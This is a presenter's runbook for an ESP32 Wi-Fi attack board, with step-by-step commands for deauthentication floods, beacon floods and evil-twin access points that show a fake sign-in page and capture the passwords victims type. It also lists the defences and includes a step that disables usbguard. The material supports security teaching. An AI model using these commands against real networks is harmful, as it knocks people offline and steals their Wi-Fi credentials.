# ESP32 Deauther — Demo Runbook

Keep this open on a second screen. Section 1 is all you need; everything
after it is reference.

---

# 1. QUICK START

### Connect to the board

```bash
cd /mnt/drive_d/Projects/CYB/esp/esp8266_deauther/esp32_deauther/tools
./.bin/arduino-cli monitor -p /dev/ttyUSB0 --config baudrate=115200
```

Nothing prints at first — that's normal, the board already booted.
**Type `status` and press Enter** to confirm you're connected.

You want to see `injection available`. That one line means everything works.

**Exit:** `Ctrl-C`

### The demo — evil twin (start here)

```
twin demo
```

Brings up a **WPA2** network called **etwin**, password **12345678**.

1. Join `etwin` from a phone — you WILL be asked for the password, type `12345678`
2. Point out: the ESP32 just created a fully encrypted network on demand

> **The phone asks for the password because `etwin` is a name it has never
> seen.** A silent auto-join only happens for a network the phone already
> has saved. To demonstrate that, see section 2B — you must clone a network
> the victim phone already trusts.

Then the phishing version:

```
twin stop
twin manual "Free_WiFi" 1
```

1. Join `Free_WiFi` from the phone
2. **The sign-in page appears by itself**
3. Volunteer types any password
4. It prints in your terminal instantly:

```
================================================
  CREDENTIAL CAPTURED
  network : Free_WiFi
  password: whatever_they_typed
  from    : 192.168.4.2  (DC:45:46:08:88:D3)
================================================
```

```
twin creds       list all captures
twin stop        finish
```

### If anything goes wrong

```
stop             stops everything, returns to idle
```

Still stuck? Tap **EN/RST** on the board. It reboots in 2 seconds and the
monitor stays connected.

---

# 2. THE THREE DEMOS

## A. Evil twin — phishing (open network)

```
twin manual "Free_WiFi" 1
   ... phone joins, portal appears, password typed ...
twin creds
twin stop
```

**The point:** nobody broke encryption. The user typed the password into a
page that merely looked official.

**The tell to teach:** the network is *open*. The ESP32 cannot clone WPA2
without the real key. A network that always asked for a password and
suddenly doesn't is not the network you think it is.

## B. Evil twin — silent (WPA2, you know the key)

**Setup required.** The victim phone must already have the network saved,
otherwise it will simply prompt for a password like any new network.

1. A second phone or a router creates `LabNet` with password `12345678`
2. The **victim** phone joins `LabNet` once, so the credentials are saved
3. Then on the ESP32:

```
twin manual "LabNet" 1 key 12345678
```

4. Turn the real `LabNet` off — the victim phone **rejoins by itself**,
   no prompt, no portal, nothing on screen changes

Or, leaving the real AP running, the full version:

```
scan aps
twin start N deauth key 12345678
```

Kicked off the real network, silently re-associates with yours.

```
twin stop
```

**The point:** WPA2-PSK authenticates the **network**, not the **access
point**. Anyone holding the password can be a perfect impersonator. On a
network where the key is on a poster or in a group chat, that's everyone.

**There is no tell.** That's what makes it worth showing.

**The fix:** WPA3-SAE or 802.1X, where the client verifies the AP.

## C. Deauth — denial of service

```
scan aps
aps                      note the number of your WPA2 hotspot
select ap 3
deauth
status                   confirms ~100 frames/s going out
deauth stop
```

A device connected to that hotspot drops within a second or two.

> **Use a WPA2 target — a phone hotspot set to WPA2.**
> A **WPA3** network will ignore deauth completely. That is the defence
> working, but it looks like your tool is broken.

**The strongest version:** run it against WPA2, then against WPA3. Same
command, opposite outcomes. That contrast is worth more than the attack.

## D. Beacon flood (optional, quick)

```
ssid add FreeWiFi
ssid random 12
beacon
   ... check the phone's WiFi list - a wall of fake networks ...
beacon stop
```

**Note:** this only makes *names* appear. There's no network behind them.
Anyone who taps one connects to the real AP. It's scanner confusion, not
capture — use the evil twin for that.

---

# 3. FULL COMMAND REFERENCE

### Scanning
```
scan aps                 find access points (passive, harmless)
scan stations [sec]      find clients of known APs (default 20s)
scan sniffer             raw sniffer, counts deauth frames
scan stop
aps                      list access points
stations                 list clients
ssids                    list fake SSIDs
```

### Selecting targets
```
select ap 3              toggle AP #3
select ap all            select every AP
select ap none           clear
select sta 0             toggle station #0
select sta all | none
```

### Attacks
```
deauth                   disconnect selected targets
deauth all               disconnect everything in range
deauth stop
beacon | beacon stop     broadcast the fake SSID list
probe  | probe stop      fake clients hunting for those SSIDs
stop                     stop absolutely everything
```

### Fake SSIDs
```
ssid add <name>          add one (WPA2-looking)
ssid add <name> open     add one that looks open
ssid random 12           generate 12 random names
ssid clone               copy selected real APs into the list
ssid remove 3
ssid clear
```

### Evil twin
```
twin demo                            WPA2 twin "etwin" / "12345678"
twin manual "Free_WiFi" 1            open twin, invented name, channel 1
twin manual "Cafe" 6 key MyPass123   WPA2 twin with a known key
twin start 2                         clone AP #2 (open, clones BSSID too)
twin start 2 deauth                  clone + push clients off the real one
twin start 2 key RealPassword        clone as WPA2 - silent join
twin creds                           show captured passwords
twin clear                           wipe captures
twin stop
```

`key` needs **8+ characters** — WPA2's hard minimum. Shorter is rejected.

### Settings and info
```
status                   what is running right now
channel 6                park the radio on a channel
deauthrate 100           deauth rounds per target per second (1-1000)
txpower 14               dBm, 2-20. Lower if the board resets
clear                    empty every list
reboot
help
```

---

# 4. OTHER INTERFACES

## OLED + buttons

```
UP / DOWN    move            hold = fast scroll
OK           select/toggle   HOLD = BACK
```

A `◄` in the title bar means you can go back. Menu:
`Scan · Access points · Stations · Attacks · Evil twin · Monitor · Info`

**Monitor** is the screen to leave facing the room: packets/s, deauth
frames/s, frames sent, and a `DEAUTH STORM` warning.

## Web dashboard

Join WiFi **esp32-lab** / **deauther**, open **http://192.168.4.1/**

Tabs: Scan · SSIDs · Attack · Evil twin · Settings · Console

> The dashboard drops out whenever the radio changes channel (scans,
> attacks) and disappears entirely when the evil twin takes port 80.
> **While a twin is running, the console moves to `http://192.168.4.1/admin`**
> — join the rogue AP yourself and control it from there.
>
> For a live demo, use serial. It never disconnects.

---

# 5. FLASHING

Always **exit the serial monitor first** (`Ctrl-C`) — it holds the port.

```bash
cd /mnt/drive_d/Projects/CYB/esp/esp8266_deauther/esp32_deauther/tools
./flash.sh
```

If it says *"not in download mode"*: hold **BOOT**, tap **EN/RST**, release
**BOOT**, run again.

---

# 6. TROUBLESHOOTING

| Symptom | Cause | Fix |
|---|---|---|
| `����������` garbage | wrong baud rate | must be `115200` |
| Nothing prints after connecting | board already booted, nothing new to say | type `status`, or tap EN/RST |
| `port is busy` when flashing | serial monitor still open | `Ctrl-C`, or `pkill -f serial-monitor` |
| No `/dev/ttyUSB0` | **usbguard blocked it** | see below |
| Deauth "does nothing" | target is **WPA3** | use a WPA2 hotspot |
| Portal won't load on phone | — | fixed; if it recurs, `twin stop` then restart |
| Fake APs not on phone | — | fixed via probe responses |
| Board resets when attacking | brownout | `txpower 11`, better cable, or a power bank |
| OLED blank | wrong I²C address | try `0x3D` in `config.h` |

### usbguard — the one that wasted hours

Symptom: `/dev/ttyUSB0` missing or appears then vanishes. Looks exactly
like a bad cable. It isn't.

```bash
sudo sh -c 'for b in /sys/bus/usb/devices/usb*/authorized_default; do echo 1 > $b; done
            for d in /sys/bus/usb/devices/*/; do [ -f "$d/idVendor" ] && \
              [ "$(cat $d/idVendor)" = 10c4 ] && echo 1 > "$d/authorized"; done'
ls /dev/ttyUSB*
```

Permanent fix:
```bash
sudo systemctl disable --now usbguard
gsettings set org.gnome.desktop.privacy usb-protection false
```

Note: stopping the service is **not** enough on its own — it leaves
`authorized_default=0` on every bus, so new devices are still auto-denied.
Run the one-liner above too.

### Boot banner tells you what happened

```
last reset: power-on (normal)      healthy
last reset: BROWNOUT ...           power supply, not code
last reset: TASK WATCHDOG ...      firmware hang
last reset: PANIC ...              crash, backtrace above
```

---

# 7. PRE-DEMO CHECKLIST

- [ ] `./flash.sh` completed, board on latest firmware
- [ ] `status` shows **`injection available`**
- [ ] `[oled] ready` in the boot banner (if using the display)
- [ ] WPA2 phone hotspot on, second device connected to it, for the deauth demo
- [ ] `twin demo` tested — `etwin` appears on your phone
- [ ] `twin manual "Free_WiFi" 1` tested — sign-in page pops up
- [ ] Serial monitor projected so the room sees captures land
- [ ] Board on a power bank if the laptop USB has been flaky

---

# 8. WHAT TO SAY

**Deauth** — 802.11 management frames carry no authentication. Any radio
can forge "you are disconnected" as any AP. That's why 802.11w / Protected
Management Frames exists, and why WPA3 makes it mandatory.

**Evil twin, open** — no encryption was broken. The user typed the password
into a page that looked official. The failure is in the human, not the
cipher.

**Evil twin, WPA2** — the password proves the network knows a shared
secret. It does *not* prove this AP is the legitimate one. Anyone with the
key is a perfect impersonator.

**The defences** — WPA3-SAE (mutual authentication), 802.1X with
certificate validation (per-user credentials, client verifies the server),
802.11w PMF (blocks the deauth that drives clients across).

**Closing line** — every attack here is decades old and still works,
because the fixes require replacing hardware people already own.

---

*Authorised use only. Run against equipment you own or have written
permission to test.*
